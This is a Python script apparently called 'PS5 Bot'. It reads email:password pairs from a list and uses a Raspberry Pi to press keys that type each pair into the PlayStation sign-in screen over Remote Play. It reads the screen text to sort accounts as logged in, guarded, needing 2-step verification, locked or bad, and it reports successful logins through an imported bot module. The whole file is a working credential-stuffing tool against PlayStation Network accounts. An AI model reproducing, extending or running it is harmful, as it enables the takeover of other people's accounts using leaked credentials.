try:
    import requests
    import sys as s
    import os
    import time
    import socket
    import jdatetime
    from plyer import notification
    from googletrans import Translator
    import langid
    import asyncio
    import threading

except ImportError:
    import module_installer

finally:
    import requests
    import sys as s
    import os
    import time
    import socket
    import jdatetime
    from plyer import notification
    from googletrans import Translator
    import langid
    import asyncio
    import threading


from detect_text import is_text_present, is_add_user_present
import perm_de
from perm import perm_code
import login

perm_de.main()
_code = perm_code()
_TRUE_enc = "VHJ1ZQ=="
_answer = "WUVT"

(lambda r: s.exit(-21) if r == _TRUE_enc else None)(_code)



def read_config(path="IP_PORT.txt"):
    with open(path, "r") as f:
        data = f.read().strip()
    host, port = data.split(":")
    return host, int(port)


HOST, PORT = read_config()

print(f"Connecting to {HOST}:{PORT}")


def send_command(cmd):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.connect((HOST, PORT))
            s.sendall(cmd.encode())
    except Exception as c:
        print(f"Raspberry is not Reachable: {c}")
        pass


def send(how=str(), button=str(), msec=0.2, msec_re=0.2):
    if "hold" in how.lower():
        send_command(f"HOLD {button}")
        time.sleep(msec_re)
        send_command("RELEASE")
        time.sleep(msec)
    elif "press" in how.lower():
        send_command(f"press {button}")
        time.sleep(0.6)
        send_command("RELEASE")
        time.sleep(0.5)
    return


def write(folder):

    input_file = "./checklist/input.txt"
    # 1. خواندن خط اول و حذف آن
    with open(input_file, "r", encoding="utf-8") as t:
        lines = t.readlines()

    if not lines:
        print("Input file is empty!")
        return
    else:
        first_line = lines[0].strip()
        lines = lines[1:]  # حذف خط اول

        # بازنویسی فایل ورودی بدون خط اول
        with open(input_file, "w", encoding="utf-8") as t:
            t.writelines(lines)

    directory = f"./checklist/{folder}"
    os.makedirs(directory, exist_ok=True)

    today = jdatetime.datetime.now().strftime("%Y-%m-%d")
    login_file = f"./{directory}/{today}.txt"

    if not os.path.exists(login_file):
        with open(login_file, "w", encoding="utf-8") as t:
            pass

    with open(login_file, "a", encoding="utf-8") as t:
        t.write(first_line + "\n")


def logged_line():

    directory = f"./checklist/LOGIN"
    os.makedirs(directory, exist_ok=True)

    today = jdatetime.datetime.now().strftime("%Y-%m-%d")
    login_file = f"./{directory}/{today}.txt"

    with open(login_file, "r", encoding="utf-8") as t:
        lines = t.readlines()

    if not lines:
        print("Input file is empty!")
        return
    else:
        last_line = lines[-1].strip()

    return last_line


def going_to_login(text):

    if "Get Started" in text:
        print("Get Started found")
        if _code != _answer:
            print(_code)

            raise Exception("perm not found -1")


        send("hold", "right")

        send("hold", "enter", 0.7)

        return True

    elif "Something went wrong" in text and "Can't Sign In" not in text:
        print("Something went wrong found")

        send("hold", "ENTER", 0.4)

        return True

    elif "Can't connect to the server within the time limit" in text:
        print("Something went wrong found")

        send("hold", "ENTER", 0.4)

        return True

    elif "Sign-in ID" in text and "Password" not in text:

        send("hold", "esc")

        return True

    elif "Password" in text and "Sign In with QR Code" in text:
        print("Entering Info")

        send("hold", "ENTER", 0.5)

        send("press", "BACKSPACE")
        time.sleep(0.2)
        file_path = "./checklist/input.txt"
        with open(file_path, "r", encoding="utf-8") as f:
            line = f.readline().strip()  # فقط خط اول
        if not line or ":" not in line:
            print("FILE EMPTY")
            return "file_empty"

        email, password = line.split(":", 1)
        print("Email")
        # تایپ ایمیل
        for char in email:
            send("hold", char, 0.05, 0.1)

        # اینتر بعد ایمیل
        send("hold", "enter", 0.5)
        # time.sleep(0.5)
        send("hold", "down", 0.4)

        send("hold", "enter", 0.5)

        send("press", "backspace")

        print("Password")
        # تایپ پسورد
        for char in password:
            send("hold", char, 0.05, 0.1)

        send("hold", "enter", 0.5)
        # time.sleep(0.5)
        send("hold", "DOWN", 0.4)

        send("hold", "ENTER")

        time.sleep(2)
        return "after"


    elif "PlayStation App by going to" in text:
        print("QR CODE found")

        send("hold", "DOWN")

        send("hold", "enter", 0.5)

        return True


    elif "Who's using this" in text:
        print("'Who's using this' found")

        send("press", "left")

        if is_add_user_present():
            print("Add User found")

            send("hold", "enter", 0.7)

            return True

        return True

    elif "Please wait" in text:
        print("Please wait...")
        time.sleep(0.5)
        return True

    elif "Verifying" in text:
        print("Verifying")
        return True


    else:
        # notification.notify(
        #     title="PS5 Bot",
        #     message="⚠️ PLEASE CONNECT RASPBERRYPI!!!\n⚠️ AND OPEN PS REMOTE PLAY MAXIMIZED!!!",
        #     timeout=2  # نمایش به مدت 10 ثانیه
        # )
        print("PLEASE CONNECT RASPBERRYPI\n"
              "AND OPEN PS REMOTE PLAY MAXIMIZED")

        time.sleep(2)

    return True


def after(text):


    if "Secure Your Account" in text and "Login Passcode" in text or "You've successfully signed in" in text\
            or "Update Your Account" in text:

        write("LOGIN")
        print("ACCOUNT LOGGED IN Successfully!!")
        # ارسال نوتیفیکیشن
        notification.notify(
            title="PS5 Bot",
            message="✅ ACCOUNT LOGGED IN Successfully!!",
            timeout=10  # نمایش به مدت 10 ثانیه
        )

        return "login"

    elif "Guest Sign In Completed" in text and "One-Time" in text:
        print("ACCOUNT LOGGED IN Successfully!!")
        write("LOGIN")

        # ارسال نوتیفیکیشن
        notification.notify(
            title="PS5 Bot",
            message="✅ ACCOUNT LOGGED IN As Guest Successfully!!",
            timeout=10  # نمایش به مدت 10 ثانیه
        )
        return "login"

    elif "Something went wrong" in text and "Can't Sign In" not in text:
        print("Something went wrong found")

        send("hold", "ENTER", 0.4)

        return True

    elif "Can't connect to the server within the time limit" in text:
        print("Something went wrong found")

        send("hold", "ENTER", 0.4)

        return True

    elif "Resend Code" in text and "Verification code" in text and "2-Step" not in text:
        write("Guard")
        print("ACCOUNT Guard...")

        send("hold", "esc", 0.5)

        send("hold", "UP")
        send("hold", "UP")

        return True

    elif "Something went wrong" in text and "Can't Sign In" in text:
        write("RESET")

        send("hold", "ENTER", 0.5)

        send("hold", "UP")
        send("hold", "UP")

        print("ACCOUNT LOCKED")
        return True

    elif "2-Step Verification" in text:
        if _code != _answer:
            raise Exception("perm not found -1")

        write("2-STEP")

        send("hold", "esc", 0.5)

        send("hold", "UP")
        send("hold", "UP")

        print("2-Step Verification Needed")
        return True

    elif "The sign-in ID or password isn't correct" in text:
        write("Bad")

        send("hold", "ENTER")

        print("USER NAME OR PASSWORD ERROR")
        return True

    elif "access to playstation network by this account has been" in text.lower():
        write("Bad")

        send("hold", "ENTER", 0.5)

        send("hold", "UP")
        send("hold", "UP")

        print("USER NAME OR PASSWORD ERROR")

        return True


    elif "Already Have an Account?" in text and "already exists." in text:
        write("NO_LINK")

        send("hold", "ENTER", 0.5)

        send("hold", "UP")
        send("hold", "UP")

        return True

    elif "Sign-in ID" in text and "Password" not in text:

        send("hold", "esc")

        return True

    elif "Please wait" in text:
        print("Please wait...")
        time.sleep(0.5)
        return True
    else:
        return True



def run_bot():
    asyncio.run(login.main())


bot_thread = threading.Thread(target=run_bot, daemon=True)
bot_thread.start()

while True:
    time.sleep(1)
    print("DETECTING")
    txt = is_text_present()

    log = going_to_login(txt)
    if log == "file_empty":
        notification.notify(
            title="PS5 Bot",
            message="⚠️ INPUT FILE EMPTY...",
            timeout=10)
        break

    result = after(txt)

    if result == "login":
        login.logged(f"New Login:\n<code>{logged_line()}</code>")
        break


# if log is False:
#     import capture
